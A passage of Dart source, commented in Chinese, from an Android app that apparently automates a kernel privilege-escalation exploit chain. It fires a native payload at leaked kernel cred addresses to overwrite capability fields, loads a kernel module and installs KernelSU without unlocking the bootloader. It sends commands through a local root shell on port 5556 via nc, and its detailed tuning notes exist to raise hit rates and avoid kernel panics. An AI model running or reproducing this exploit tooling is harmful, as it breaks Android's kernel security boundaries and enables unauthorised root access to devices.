        _log('[probe] 解析失败: $e');
        creds = const <BigInt>[];
      }
      _log('[probe] 捕获 cred ${creds.length} 个');
      for (final c in creds) {
        _log('[probe] cred=${_hex(c)} bit16=${(c >> 16) & BigInt.one}');
      }
      if (creds.isNotEmpty) {
        _stage(StageId.probe, StageStatus.ok, detail: '${creds.length} 个候选');
        _advice();
        return;
      }
      if (await _rebooted()) {
        _stage(StageId.probe, StageStatus.failed, detail: '设备重启');
        _stop = true;
        return;
      }
    }
    _stage(StageId.probe, StageStatus.failed,
        detail: '无候选（perf 不可用/未 permissive）');
    lastError = '候选进程没有产出 cred';
    _advice();
  }

  Future<List<BigInt>> _currentCreds() async {
    final cat = await ShizukuShell.run('cat $workDir/probe.log');
    return _parseCreds(cat.out);
  }

  Future<String> _runShot({
    required StageId stage,
    required int stageFrom,
    required int tries,
    String? tryList,
    int timeoutMs = 300000,
  }) async {
    final s = _byId[stage]!;
    s.runs++;
    final logPath = '$workDir/${stage.name}_${_ts()}.log';
    var env = x645StageEnv(
      stageFrom: stageFrom,
      stageTo: 2,
      tries: tries,
      prePipes: prePipes,
      logPath: logPath,
    );
    if (tryList != null && tryList.isNotEmpty) {
      env += " P645_TRY_LIST='$tryList'";
    }
    await ShizukuShell.run(_prepCmd());
    await ShizukuShell.run('pkill -9 -x x645 2>/dev/null'); // 清掉上一发可能残留的孤儿，避免两份并发污染判据
    await _shotMeta(stage.name);
    _log('[${stage.name}] 开打 tries=$tries 参数集=${optParamSet.name}'
        '（PRE_PIPES=$prePipes PIPE512=64 PIPE_K=4 THRESH=32）');
    final r = await ShizukuShell.run(
      'cd $workDir && $env ./x645 2>&1; echo "RC=\$?"',
      timeoutMs: timeoutMs,
    );
    if (r.all.isNotEmpty) _log(r.all);
    // ★ 每发打完都用 -9 清一遍：载荷的 exec 竞速会留下大量同名子进程，
    // 原来的 `pkill -x x645`（SIGTERM）杀不掉它们，实测会累积到 300 个，
    // 把整机 load 顶到 300+、空闲温度从 32°C 抬到 51°C、管道页预算占满，
    // 之后每一发都在"热机 + 预算耗尽"的条件下开打，命中率断崖下跌。
    await _killStrays();
    final lg = await ShizukuShell.run('cat $logPath 2>/dev/null');
    return lg.out;
  }

  Future<void> _run64560Phase1() async {
    final s = _byId[StageId.phase1]!;
    _stage(StageId.phase1, StageStatus.running);
    phase = 'phase1 cap_bset';
    for (var run = 0; run < 3 && !_stop; run++) {
      final creds = await _currentCreds();
      if (creds.isEmpty) {
        _stage(StageId.phase1, StageStatus.failed, detail: '候选消失');
        return;
      }
      // 只取前 8 个候选、内层 8 次（= v1.0.16 行为）。
      // 实测（2026-10-27）：扩大到 14 个候选 + tries=14 无收益（3 发全 miss），
      // 反而把单发从 3.5 分钟拉长到 6 分钟 ⇒ 保持 8/8。
      final targets = creds
          .take(8)
          .map((c) => _hex(c + BigInt.from(calib.offCapBset)))
          .join(',');
      if (!await _ensureAwake()) {
        _log('[wake] 屏幕唤不醒，放弃本轮（doze 状态下打必亏）');
        _stop = true;
        return;
      }
      await _killBackground('phase1');
      await _envProbe('phase1');
      final lg = await _runShot(
        stage: StageId.phase1,
        stageFrom: 1,
        tries: 8,
        tryList: targets,
      );
      _countTries(lg, phase1OrPhase2: StageId.phase1);
      final v = await _pollVerdict('CAPBND_ZERO', 60);
      if (v != null) {
        s.hits = s.hits == 0 ? 1 : s.hits;
        _log('[phase1] HIT: $v');
        _stage(StageId.phase1, StageStatus.ok, detail: v);
        _advice();
        return;
      }
      if (await _rebooted()) {
        _stage(StageId.phase1, StageStatus.failed, detail: '设备重启');
        _stop = true;
        return;
      }
      _advice();
    }
    _stage(StageId.phase1, StageStatus.failed, detail: 'cap_bset 未落地');
    lastError = 'cap_bset 未落地';
    _advice();
  }

  Future<void> _run64560Phase2() async {
    final s = _byId[StageId.phase2]!;
    _stage(StageId.phase2, StageStatus.running);
    phase = 'phase2 cap_effective';
    for (var run = 0; run < 3 && !_stop; run++) {
      final v1 = await _pollVerdict('CAPBND_ZERO', 5, writeLog: false);
      String? cred;
      if (v1 != null) {
        // 取**最后**一条（最新命中），firstMatch 会拿到上一发的旧候选
        final all = RegExp(r'CRED=(0x[0-9a-fA-F]+)').allMatches(v1).toList();
        cred = all.isEmpty ? null : all.last.group(1);
      }
      if (cred == null) {
        final creds = await _currentCreds();
        if (creds.isEmpty) {
          _stage(StageId.phase2, StageStatus.failed, detail: '找不到已清零的候选');
          return;
        }
        cred = _hex(creds.first);
      }
      final c = _fromHex(cred);
      // 与 v1.0.16 相同：同一个 cred 的 (cap_permitted → cap_effective) 重复三次。
      // 实测（2026-10-27）：换成多个不同 cred、或把写入值改成 0x10000，均未证明更好
      // （见 issue #5 的未验证清单）⇒ 这里保持原样，改动一律先验证再上。
      final p = _hex(c + BigInt.from(calib.offCapPermitted));
      final ch = _hex(c + BigInt.from(calib.offCapEffective));
      final list = '3:$p:$ch,3:$p:$ch,3:$p:$ch';
      if (!await _ensureAwake()) {
        _log('[wake] 屏幕唤不醒，放弃本轮（doze 状态下打必亏）');
        _stop = true;
        return;
      }
      await _killBackground('phase2');
      await _envProbe('phase2');
      final lg = await _runShot(
        stage: StageId.phase2,
        stageFrom: 1,
        tries: 5,
        tryList: list,
      );
      _countTries(lg, phase1OrPhase2: StageId.phase2);
      final v = await _pollVerdict('CAPEFF_OK', 90);
      if (v != null) {
        s.hits = s.hits == 0 ? 1 : s.hits;
        _log('[phase2] HIT: $v');
        _stage(StageId.phase2, StageStatus.ok, detail: v);
        _advice();
        return;
      }
      if (await _rebooted()) {
        _stage(StageId.phase2, StageStatus.failed, detail: '设备重启');
        _stop = true;
        return;
      }
      _advice();
    }
    _stage(StageId.phase2, StageStatus.failed, detail: 'cap_effective 未落地');
    lastError = 'cap_effective 未落地';
    _advice();
  }

  Future<String?> _pollVerdict(String pattern, int seconds,
      {bool writeLog = true}) async {
    for (var i = 0; i < seconds; i += 2) {
      if (_stop) return null;
      final r = await ShizukuShell.run(
          'grep -aE "$pattern" $workDir/probe.log 2>/dev/null | tail -2');
      final t = r.out.trim();
      if (t.isNotEmpty) {
        if (writeLog) _log('[verdict] $t');
        return t;
      }
      await _sleep(2000);
    }
    return null;
  }

  Future<void> _run64560Root() async {
    _stage(StageId.root, StageStatus.running, detail: '等模块加载…');
    phase = '加载模块';
    final v = await _pollVerdict('ROOT_OK', 90);
    if (v != null) {
      _stage(StageId.root, StageStatus.ok, detail: v.split('\n').last);
      // 有 root 了：核对内核镜像 + 看 dmesg 里 KSU/模块的落地情况
      await _diagRoot('root');
      // 顺手把「上次为什么重启」也抓下来（pstore/ramoops 只有 root 能读）
      await collectLastCrash();
      _advice();
      return;
    }
    // 模块没加载：看 probe 日志里的错误
    final r = await ShizukuShell.run(
        'grep -aE "FINIT|INITMOD|TRYLOAD|AFTER_MOD|KLOG" $workDir/probe.log | tail -12');
    if (r.out.trim().isNotEmpty) _log(r.all);
    _stage(StageId.root, StageStatus.failed, detail: '模块未加载');
    lastError = '模块未加载（看日志 FINIT errno）';
    _advice();
  }

  // ------------------------------------------------------------------ 温度直读
  //
  // `/sys/class/thermal/thermal_zone0/temp` 是 `-r--r--r--`（0444），**普通 App 直接读就行**，
  // 不需要 shell/Shizuku。所以高频采样（2s）不会带来任何进程开销；
  // 参考实现的监控线程也是 2 秒一采样，但它是每条命令都走 shell，我们这里省掉这一步。

  static const String _tempPath = '/sys/class/thermal/thermal_zone0/temp';
  static const String _tempTypePath = '/sys/class/thermal/thermal_zone0/type';

  /// 读 CPU 温度（m℃）；失败/异常值返回 0
  static int readTempMc() {
    try {
      final raw = File(_tempPath).readAsStringSync().trim();
      final v = int.tryParse(raw) ?? 0;
      // 范围校验：只认 10–120°C，其余当坏值（瞬时抖动/读文件撞上更新）
      if (v <= 10000 || v >= 120000) return 0;
      return v;
    } catch (_) {
      return 0;
    }
  }

  static String readTempZoneName() {
    try {
      final t = File(_tempTypePath).readAsStringSync().trim();
      return t.isEmpty ? 'zone0' : t;
    } catch (_) {
      return 'zone0';
    }
  }

  /// 清理上一轮残留的原生进程。
  ///
  /// **必须做**：载荷的 exec 竞速会 fork 出大量同名进程（实测量到过 300 个 x645 常驻），
  /// 父进程被结束/超时杀掉后这些子进程仍然活着——每个都握着 54000 个定时器和一堆管道页。
  /// 后果：整机 load 飙到 300+、空闲温度从 32°C 升到 51°C、管道预算被占满，
  /// 于是后面每一发都在"热机 + 预算耗尽"的条件下开打，命中率断崖式下跌。
  /// [withPc] 只有「链开始前 / 链结束后」才能连 `pc` 一起清。
  /// **每发结束后绝对不能杀 pc**：它是判据生产者（CAPBND_ZERO / CAPEFF_OK / ROOT_OK 都由它打印）
  /// 兼模块加载者，杀了它 ⇒ 即使写成功也拿不到 verdict（真机实测：P1 明明
  /// `stage_done st=1 leak=0x… tgt=…` 命中候选，probe.log 却只剩一行 `Killed` ⇒ 全被记成 miss）。
  Future<void> _killStrays({bool withPc = false}) async {
    final r = await ShizukuShell.run(
        'N1=\$(pgrep -x x645 | wc -l); N2=\$(pgrep -x pc | wc -l); '
        'pkill -9 -x x645 2>/dev/null; '
        '${withPc ? 'pkill -9 -x pc 2>/dev/null; ' : ''}'
        'sleep 1; echo "\$N1 \$N2 \$(pgrep -x x645 | wc -l)"');
    final t = r.out.trim().split(RegExp(r'\s+'));
    if (t.length >= 3) {
      final before = int.tryParse(t[0]) ?? 0;
      final pcN = int.tryParse(t[1]) ?? 0;
      if (before > 0 || pcN > 0) {
        _log('[clean] 清掉残留进程：x645=$before pc=$pcN ⇒ 现在剩 ${t[2]} 个');
      }
    }
  }

  /// 开打前清理后台（默认关闭；开关在「选项」里）
  ///
  /// **只清理第三方 App 的后台进程，绝不碰系统/供应商服务。**
  /// 实现要点（踩过的坑）：
  /// - 不用 `am kill-all`：它会连系统里的后台服务一起杀（用户实测被杀后相机/蓝牙等服务异常）。
  /// - 不用 `pm list packages` 之外的白名单：取 `pm list packages -3`（第三方）与当前在跑的进程名求交集，
  ///   再用 `am kill <pkg>`（只杀**可安全杀**的后台进程，前台不动）。
  /// - 进程名必须用 `ps -A -o args`（完整 cmdline）；`-o NAME` 会被截断到 15 字符，
  ///   长包名（com.tencent.mobileqq）根本匹配不上。
  /// - 显式跳过：本 App 自己、Shizuku、KernelSU 管理器（杀了会断掉自己的通道）。
  Future<void> _killBackground(String tag) async {
    if (!optKillBg) return;
    // 三件事分开做，全部在 Dart 侧求交集：
    // ① 取第三方包清单；② 取当前在跑的进程名（ps -A -o args，完整 cmdline）；
    // ③ 只对交集里的包下发 am kill。
    // 不在 shell 里写 while/for + here-doc：Shizuku 通道一次只跑一条命令，
    // here-doc 正文必须另起一行 ⇒ 之前真机上恒定输出「0 个」。
    final before = await ShizukuShell.run('ls /proc 2>/dev/null | grep -cE "^[0-9]"');
    final n0 = int.tryParse(before.out.trim()) ?? 0;
    final tpR = await ShizukuShell.run('pm list packages -3 2>/dev/null');
    final third = <String>{};
    for (final l in tpR.out.split('\n')) {
      final t = l.trim();
      if (t.startsWith('package:')) third.add(t.substring(8));
    }
    final psR = await ShizukuShell.run('ps -A -o args 2>/dev/null');
    final running = <String>{};
    for (final l in psR.out.split('\n')) {
      final t = l.trim();
      if (t.isEmpty) continue;
      var name = t;
      final sp = name.indexOf(RegExp(r'[ :]'));
      if (sp > 0) name = name.substring(0, sp);
      running.add(name);
    }
    const skip = <String>{
      'moe.shizuku.privileged.api',
      'me.weishu.kernelsu',
    };
    final targets = running
        .where((p) => third.contains(p))
        .where((p) => !p.startsWith('com.noworld.rootkit'))
        .where((p) => !skip.contains(p))
        .toList()
      ..sort();
    if (targets.isEmpty) {
      _log('[killbg:$tag] 没有需要清理的第三方后台'
          '（第三方包=${third.length} 进程=${running.length} rc=${tpR.code}/${psR.code}）');
      return;
    }
    final cmd = targets.map((p) => 'am kill ${_shq(p)} >/dev/null 2>&1').join('; ');
    await ShizukuShell.run(cmd);
    await _sleep(1200);
    final after = await ShizukuShell.run('ls /proc 2>/dev/null | grep -cE "^[0-9]"');
    final n1 = int.tryParse(after.out.trim()) ?? 0;
    _log('[killbg:$tag] 已清理第三方后台 ${targets.length} 个'
        '（${targets.join(",")}）${(n0 > 0 && n1 > 0) ? " · 进程 $n0 → $n1" : ""}');
    if (!await ShizukuShell.checkPermission()) {
      _log('[killbg:$tag] ⚠ Shizuku 掉线：请重新授权后再跑');
    }
  }

  /// 开打前的环境探针（用来回答"是不是后台 App 干扰"这类问题）
  ///
  /// 每发之前打一行 `[envprobe]`，把**会直接影响竞态/落位/回收**的现场量记下来：
  /// · 唤醒态（Dozing/Sleep 时命中率会崩，AGENTS 里有硬数据）
  /// · 内存（MemAvailable / Dirty / SwapFree）—— 页回收竞争的强弱
  /// · pipe 页预算（`pipe-user-pages-soft/hard`）—— 别的进程占多了，F_SETPIPE_SZ 会 EPERM，
  ///   载体变小 ⇒ 落位率下降 ⇒ 更容易 panic（日志里的 `v8_pipe first F_SETPIPE_SZ=-1`）
  /// · 后台进程数 + 内存前三名 —— 直接对应"其它 App 在后台"这个假设
  Future<void> _envProbe(String tag) async {
    try {
      final r = await ShizukuShell.run(
        'echo W=\$(dumpsys power 2>/dev/null | grep -m1 mWakefulness= | cut -d= -f2)'
        '; echo MA=\$(grep -m1 MemAvailable /proc/meminfo | tr -s " " | cut -d" " -f2)'
        '; echo DIRTY=\$(grep -m1 Dirty /proc/meminfo | tr -s " " | cut -d" " -f2)'
        '; echo SWF=\$(grep -m1 SwapFree /proc/meminfo | tr -s " " | cut -d" " -f2)'
        '; echo NPROC=\$(ls /proc 2>/dev/null | grep -cE "^[0-9]")'
        // pipe 页预算文件是 0600，shell 读不到（su 才行）；用 ps 的前三大户间接判断后台压力
        '; echo TOP=\$(ps -A -o rss,args 2>/dev/null | sort -rn | head -3'
        ' | sed -E "s/^ +//" | cut -d" " -f1,2 | tr "\\n" ",")');
      final m = <String, String>{};
      for (final line in r.out.split('\n')) {
        final i = line.indexOf('=');
        if (i > 0) m[line.substring(0, i).trim()] = line.substring(i + 1).trim();
      }
      final wake = m['W'] ?? '';
      _log('[envprobe:$tag] 唤醒=$wake 内存可用=${m['MA'] ?? '?'}KB '
          'Dirty=${m['DIRTY'] ?? '?'}KB swap=${m['SWF'] ?? '?'}KB '
          '进程=${m['NPROC'] ?? '?'} 内存前三(仅参考·不会被杀)=${m['TOP'] ?? '?'}');
      if (wake.isNotEmpty && wake != 'Awake') {
        _log('[envprobe:$tag] ⚠ 屏幕不在 Awake（$wake）⇒ 会先点屏唤醒；'
            '若仍 Dozing/Sleep，命中与落位都会显著变差');
      }
    } catch (_) {}
  }

  /// 确保屏幕是 Awake（Dozing 直接开打必亏）
  Future<bool> _ensureAwake() async {
    for (var i = 0; i < 3; i++) {
      final w = await ShizukuShell.run(
          'dumpsys power 2>/dev/null | grep -m1 mWakefulness= | cut -d= -f2');
      final v = w.out.trim();
      if (v == 'Awake') return true;
      _log('[wake] 当前 $v ⇒ 点屏唤醒（第 ${i + 1}/3 次）');
      await ShizukuShell.run(
          'input keyevent 224; svc power stayon true; input tap 540 1200');
      await _sleep(1500);
    }
    final w = await ShizukuShell.run(
        'dumpsys power 2>/dev/null | grep -m1 mWakefulness= | cut -d= -f2');
    return w.out.trim() == 'Awake';
  }

  /// 开打前的温度闸（读 thermal_zone0，单位 m℃）
  ///
  /// 分级参考同类公开实现的温度方案（三档写死）：
  ///   · **≤40°C = 最佳**      → 直接打
  ///   · **40–55°C = 可用**    → 照打，日志提醒
  ///   · **>55°C = 偏高**      → 先等降温（10s × 30 = 最多 5 分钟）
  /// 另外两点也照抄：
  ///   · 读数做取值范围校验（只接受 10000–120000，挡掉异常/瞬时的坏值）
  ///   · **跑链期间不读**（同类实现的监控面板此时直接显示"已暂停读取"）
  /// 开打前预创建的 pipe 数。**这个值直接决定 512KB 管道载体能不能建起来**：
  /// uid 2000 的管道页预算 = pipe-user-pages-soft = 16384 页（64MB），
  /// 每多一个 pipe 就吃掉若干页，预算一满，后续 fcntl(F_SETPIPE_SZ, 512KB) 全部 EPERM。
  ///
  /// 真机 A/B（docs/2026-10-26_AB_管道预算与panic率.md，冷机 25–32°C）：
  ///   PRE_PIPES=20000 → F_SETPIPE_SZ=-1(EPERM)  16/26 = 62%（panic 12%）
  ///   PRE_PIPES=512   → F_SETPIPE_SZ=524288     37/46 = 80%（panic 7%）
  ///                     （两组独立复现：88% = 23/26、70% = 14/20）
  ///   PRE_PIPES=0     → 也成功，但只有 13/20 = 65%（预建的那批 pipe 本身也在帮忙）
  ///   PRE_PIPES=2048  → 又变 -1（2048×8页 = 16384，正好撞上限）
  /// 所以只能取 ≤512。
  /// **新版（默认）**：512 —— 让 512KB 管道载体能建起来（真机 A/B：落位 62% → 80%）
  static const int kPrePipesModern = 512;

  /// **classic（v1.0.16 的行为）**：20000 —— 预建管道把 uid 2000 的 64MB 预算占满，
  /// 512KB 载体必然 EPERM。保留它只为"回退对比/排障"，默认不用。
  static const int kPrePipesClassic = 20000;

  /// 当前生效的预建管道数
  int get prePipes =>
      optParamSet == ParamSet.classic ? kPrePipesClassic : kPrePipesModern;
  static const int _tempBestMc = 40000;    // ≤40 最佳
  static const int _tempOkMc = 55000;      // ≤55 可用；>55 偏高
  static const int _tempGateTries = 30;    // 最多等 30×10s = 5 分钟

  /// 温度分档（UI 与日志共用）：0=最佳 1=可用 2=偏高
  static int tempTier(int mC) => mC <= _tempBestMc ? 0 : (mC <= _tempOkMc ? 1 : 2);

  /// 温度闸单轮判定（纯函数，离线单测覆盖档位/边界）：
  ///   rawMc==0 ⇒ skip；rawMc>limitMc ⇒ wait；rawMc>40000 ⇒ passOk；
  ///   rawMc≤40000 且 round>0 ⇒ passBest；round==0 ⇒ passSilent。
  /// 注意边界与旧实现一致：恰在 limitMc（如 normal 44.0°C）不开等，
  /// 高 1m℃（44.1°C）才 wait；等满后的放弃线也按「严格大于 abortMc」。
  static TempGateStep tempGateStep(int rawMc,
      {required int limitMc, required int round}) {
    if (rawMc == 0) return TempGateStep.skip;
    if (rawMc > limitMc) return TempGateStep.wait;
    if (rawMc > _tempBestMc) return TempGateStep.passOk;
    return round > 0 ? TempGateStep.passBest : TempGateStep.passSilent;
  }

  /// 等满 tries 轮后的放弃判定（纯函数）：仍严格大于 abortMc ⇒ 放弃本轮
  static bool tempGateAbort(int rawMc, {required int abortMc}) =>
      rawMc > abortMc;

  /// 98260 开跑温度日志行（纯函数，离线可测）：
  ///   `[98260] 开跑温度 38.5°C（<zoneName>，来源 /sys/class/thermal/thermal_zone0/temp）`
  /// 读数异常（≤0）时明说未知，不伪装成 0.0°C。
  static String format98260StartTempLog(int mc, {String zoneName = 'zone0'}) {
    if (mc <= 0) return '[98260] 开跑温度未知（$_tempPath 读数异常）';
    return '[98260] 开跑温度 ${(mc / 1000).toStringAsFixed(1)}°C'
        '（$zoneName，来源 $_tempPath）';
  }

  /// 三档温度闸。数值来自真机实测：
  /// 冷机 25–32°C 落位 80% / panic 7%；≥50°C 落位 42% / 频繁重启；
  /// 84–88°C 仍能命中但整发崩掉的比例明显上升 ⇒ 温度是概率打击。
  ///
  /// **统一预检**：只在共享的 `_preflight()` 末尾调用一次（64560 / 98260 两条路线共用，
  /// 与 requireManager 无关），预检通过后才开始跑链；链内各阶段不再调用
  /// （98260 运行期间严禁 adb/spawn，§176）。等满仍过热 ⇒ `lastError` + `_stop = true`。
  Future<void> _cooldownGate() async {
    if (optTempGate == TempGate.off) {
      _log('[temp] 温度闸已关闭（选项）⇒ 不等温直接开打');
      return;
    }
    final limitMc = optTempGate.limitMc;
    final tries = optTempGate.tries;
    final abortMc = optTempGate.abortMc;
    for (var i = 0; i < tries; i++) {
      final zoneName = readTempZoneName();
      final raw = readTempMc();      // 直读文件，不 spawn shell
      final step = tempGateStep(raw, limitMc: limitMc, round: i);
      if (step == TempGateStep.skip) {
        if (i == 0) _log('[temp] 读数异常 ⇒ 跳过温度闸');
        return;
      }
      health['T'] = '$raw';
      notifyListeners();
      final c = (raw / 1000).toStringAsFixed(1);
      if (step == TempGateStep.wait) {
        _log('[temp]（${optTempGate.title}档）机身 ${c}°C（$zoneName）偏高（>${limitMc ~/ 1000}°C），等 10s 降温'
            '（第 ${i + 1}/$tries 次）');
        await ShizukuShell.run('input keyevent 224 2>/dev/null');
        await _sleep(10000);
        continue;
      }
      if (step == TempGateStep.passOk) {
        _log('[temp] 机身 ${c}°C（$zoneName）可用（${_tempBestMc ~/ 1000}–${limitMc ~/ 1000}°C），开打');
      } else if (step == TempGateStep.passBest) {
        _log('[temp] ${c}°C（$zoneName）最佳（≤40°C），开打');
      }
      return;
    }
    final raw2 = readTempMc();
    final c2 = (raw2 / 1000).toStringAsFixed(1);
    if (tempGateAbort(raw2, abortMc: abortMc)) {
      _log('[temp] ✗（${optTempGate.title}档）等满 ${tries * 10 ~/ 60} 分钟仍有 ${c2}°C'
          '（>${abortMc ~/ 1000}°C）⇒ 放弃本轮');
      lastError = '机身 ${c2}°C 持续降不下来（${optTempGate.title}档上限 ${abortMc ~/ 1000}°C）：'
          '先关屏静置 10–15 分钟，或拔掉充电线/加散热再跑；这个温度打下去几乎必定 panic';
      _stop = true;
      return;
    }
    _log('[temp]（${optTempGate.title}档）等满 ${tries * 10 ~/ 60} 分钟仍在 ${c2}°C：'
        '照打，但 panic 概率会升高');
  }

  /// 每发打之前落一行元数据，方便事后把 panic 与温度/内存关联起来
  Future<void> _shotMeta(String stage) async {
    final t = readTempMc();
    final r = await ShizukuShell.run(
        'echo "stage=$stage param=${optParamSet.name} pre_pipes=$prePipes temp_mc=$t '
        'uptime=\$(cut -d. -f1 /proc/uptime) '
        'memfree=\$(grep MemFree /proc/meminfo | tr -s " " | cut -d" " -f2) '
        'procs=\$(ls /proc | grep -cE "^[0-9]") '
        // 频率与充电状态：热降频会改变竞态窗口的时间尺度，事后统计必须能分开这两者
        'cpu=\$(cat /sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq 2>/dev/null) '
        'chg=\$(cat /sys/class/power_supply/battery/status 2>/dev/null) '
        'ts=\$(date +%H:%M:%S)" >> /data/local/tmp/rk/meta.log 2>/dev/null');
    // 失败无所谓，纯诊断用
    if (r.code != 0) return;
  }

  Future<bool> _ksuSuReady() async {
    final r =
        await ShizukuShell.run('command -v su >/dev/null 2>&1 && echo Y || '
            '([ -x /data/adb/ksud ] && echo Y) || echo N');
    return r.out.contains('Y');
  }

  /// 自己执行 KernelSU 的用户态安装（管理器"安装"按钮做的第二件事）
  ///
  /// 相当于：
  ///   `<nativeLibDir>/libksud.so install --libadbroot <nativeLibDir>/libadbroot.so
  ///                                    --data-path /data/user_de/0/me.weishu.kernelsu`
  /// 效果：/data/adb/ksud 就位 + /data/adb/ksu/{bin,lib} 解包 + 软链；
  /// 之后内核的 sucompat 才会把 `su` 劫持到 ksud（见 kernel/feature/sucompat.c）。
  /// 全程只写 /data/adb，不需要解锁 BL、不碰 boot.img。
  Future<bool> _ksuUserspaceInstall() async {
    const pkg = 'me.weishu.kernelsu';
    // 1) 找 nativeLibDir（libksud.so / libadbroot.so 在那里）；
    //    新管理器 APK 可能把 so 只放在 APK 里（extractNativeLibs=false）⇒ 从 APK 现提取到 workDir
    final r = await ShizukuShell.run(
        'A=\$(pm path $pkg 2>/dev/null | head -1 | sed "s/^package://")'
        '; B=\$(dirname "\$A"); L=""'
        '; for d in "\$B"/lib/*; do [ -f "\$d/libksud.so" ] && [ -f "\$d/libadbroot.so" ] && { L="\$d"; break; }; done'
        '; if [ -z "\$L" ] && [ -f "\$A" ]; then '
        '  E1=\$(unzip -l "\$A" 2>/dev/null | grep -oE "[^ ]*libksud[.]so\$" | head -1); '
        '  E2=\$(unzip -l "\$A" 2>/dev/null | grep -oE "[^ ]*libadbroot[.]so\$" | head -1); '
        '  if [ -n "\$E1" ] && [ -n "\$E2" ]; then '
        '    mkdir -p $workDir/ksu_mgr; '
        '    unzip -p "\$A" "\$E1" > $workDir/ksu_mgr/libksud.so 2>/dev/null; '
        '    unzip -p "\$A" "\$E2" > $workDir/ksu_mgr/libadbroot.so 2>/dev/null; '
        '    chmod 755 $workDir/ksu_mgr/libksud.so 2>/dev/null; L=$workDir/ksu_mgr; '
        '  fi; '
        'fi; '
        'echo LIB=\$L'
        '; echo DEVDIR=/data/user_de/0/$pkg'
        '; echo HAVEDEV=\$([ -d /data/user_de/0/$pkg ] && echo 1 || echo 0)');
    final lib =
        RegExp(r'^LIB=(\S+)', multiLine: true).firstMatch(r.out)?.group(1) ??
            '';
    if (lib.isEmpty) {
      _log('[ksu] 找不到 libksud.so/libadbroot.so（pm path 拿不到 nativeLibDir，APK 里也没提取到）：${r.out.trim()}');
      return false;
    }
    _log('[ksu] 用户态安装：$lib/libksud.so install …（KernelSU 自己也是跑这一条；来源：$lib）');
    final cmd = '"$lib/libksud.so" install'
        ' --libadbroot "$lib/libadbroot.so"'
        ' --data-path /data/user_de/0/$pkg'
        ' 2>&1; echo INSTALL_RC=\$?'
        '; ls -l /data/adb/ksud /data/adb/ksu/bin/ksud 2>&1 | head -3'
        '; echo SUCHK=\$(command -v su 2>/dev/null || echo none)';
    final x =
        await ShizukuShell.run('echo ${_shq(cmd)} | nc 127.0.0.1 5556 2>&1');
    _log('[ksu] 安装结果：${x.out.trim()}');
    final ok = RegExp(r'INSTALL_RC=0').hasMatch(x.out) ||
        RegExp(r'/data/adb/ksud').hasMatch(x.out);
    return ok;
  }

  /// 上次重启的原因（panic 现场）
  ///
  /// 只有拿到 root 才读得到：`/sys/fs/pstore/*` 是 ramoops（上一次崩溃的内核日志），
  /// `/proc/last_kmsg` 是更老的接口。App 每次拿到 root 就顺手抓一次，
  /// 下次再遇到"莫名重启"时，日志里直接有 panic 的那几行。
  Future<void> collectLastCrash() async {
    try {
      final cmd = 'echo PSTORE=\$(ls /sys/fs/pstore 2>/dev/null | tr "\\n" ",")'
          '; echo RESET=\$(getprop sys.resettype 2>/dev/null)'
          '; echo LAST=\$(getprop sys.boot.reason.last 2>/dev/null)'
          '; echo ---RAMOOPS-TAIL---'
          '; for f in /sys/fs/pstore/console-ramoops* /sys/fs/pstore/dmesg-ramoops*; do'
          ' [ -f "\$f" ] && { echo "## \$f"; grep -aE "Kernel panic|Unable to handle|Internal error|BUG:|Oops|pc :|lr :|Call trace" "\$f" | tail -12; }; done'
          '; echo ---LASTKMSG---'
          '; [ -f /proc/last_kmsg ] && grep -aE "Kernel panic|Unable to handle|Internal error|BUG:|Oops" /proc/last_kmsg | tail -8'
          '; echo ---END---';
      final r =
          await ShizukuShell.run('echo ${_shq(cmd)} | nc 127.0.0.1 5556 2>&1');
      final t = r.out.trim();
      if (t.isEmpty) return;
      _log('[crash] 上次重启现场：');
      for (final l in t.split('\n')) {
        if (l.trim().isNotEmpty) _log('  $l');
      }
    } catch (_) {}
  }

  /// ⑦ 的真实状态：**模块加载成功 ≠ KernelSU 可用**
  ///
  /// 三件事要分开看：
  /// 1. `/proc/modules` 里有 `kernelsu`（insmod/finit 成功）
  /// 2. `/sys/module/kernelsu` 存在（模块真的注册进 sysfs，能区分"载入即返回"的假成功）
  /// 3. `su` 存在（**由管理器释放**，与 1/2 无关）
  Future<Map<String, String>> _ksuState() async {
    final m = <String, String>{};
    try {
      final r = await ShizukuShell.run(
          'echo MODCNT=\$(grep -c "^kernelsu" /proc/modules 2>/dev/null || echo 0)'
          '; echo SYSFS=\$([ -d /sys/module/kernelsu ] && echo 1 || echo 0)'
          '; echo MODLINE=\$(grep "^kernelsu" /proc/modules 2>/dev/null | head -1 | cut -c1-90)'
          '; echo SU=\$(command -v su 2>/dev/null || ls /data/adb/ksu/bin/su 2>/dev/null || echo)'
          '; echo KSUDIR=\$([ -d /data/adb/ksu ] && echo 1 || echo 0)'
          '; echo APP=\$(pm list packages 2>/dev/null | grep -c me.weishu.kernelsu)');
      for (final line in r.out.split('\n')) {
        final i = line.indexOf('=');
        if (i > 0)
          m[line.substring(0, i).trim()] = line.substring(i + 1).trim();
      }
    } catch (_) {}
    return m;
  }

  /// ⑦ 之后：KernelSU 模块已在 /proc/modules，但 **su 是由管理器（KSU App）释放到
  /// /data/adb/ksu/bin 的**，模块加载 ≠ su 可用。这里等最多 10s 并记录现场。
  Future<void> _afterKsuLoaded() async {
    // 1) 先等几秒（有的是 insmod 后立刻可读）
    for (var i = 0; i < 3; i++) {
      final r = await ShizukuShell.run(
          'ls /data/adb/ksu/bin/su /system/bin/su 2>/dev/null | head -1');
      if (r.out.trim().isNotEmpty) break;
      await _sleep(2000);
    }
    // 2) 还没有 su ⇒ 自己跑 KernelSU 的**用户态安装**（管理器里的"安装"做的就是这件事）
    //
    // 依据 KernelSU 源码：
    //  · kernel/feature/sucompat.c:4  `#define SU_PATH "/system/bin/su"`，
    //    在 faccessat/newfstatat/execve 上把 su 劫持成 **/data/adb/ksud**，
    //    且只有 `is_ksud_exists()` 为真时才劫持 ⇒ 没有 /data/adb/ksud 时 `su` 就是 ENOENT。
    //  · kernel/runtime/ksud.h:6 `KSUD_PATH "/data/adb/ksud"`。
    //  · 管理器的 install()（ui/util/KsuCli.kt）只是执行
    //    `<nativeLibDir>/libksud.so install --libadbroot <libadbroot.so> --data-path <deviceProtectedDataDir>`
    //    （v3.3.2 仍是这条，参数未变），
    //    而 userspace/ksud/src/utils.rs::install() 就是把自己拷到 /data/adb/ksud + 解出 assets + 建软链。
    //  ⇒ 我们已经有 root（⑥ 的自制模块），可以自己把这一步做掉，**不需要解锁 BL、不需要刷 boot.img**。
    if (await _ksuSuReady() == false) {
      // 只在「模块确实加载进内核」且「本 boot 还没试过」时才动 ksud install：
